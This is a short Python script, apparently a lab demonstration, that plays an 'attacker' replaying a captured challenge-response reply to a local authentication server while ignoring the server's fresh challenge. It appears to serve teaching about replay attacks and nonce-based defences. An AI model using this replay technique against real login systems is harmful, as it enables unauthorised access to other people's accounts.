import socket

HOST = "127.0.0.1"
PORT = 5000

def main():
    with open("saved_response.txt", "r") as f:
        stolen_response = f.read().strip()

    attacker = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    attacker.connect((HOST, PORT))

    attacker.sendall(b"Md Aminul Islam Raju")

    # ignore challenge
    _ = attacker.recv(1024)

    print("[Attacker v1] Replaying stolen response")
    attacker.sendall(stolen_response.encode())

    result = attacker.recv(1024).decode()
    print(f"[Attacker v1] Server result: {result}")

    attacker.close()

if __name__ == "__main__":
    main()
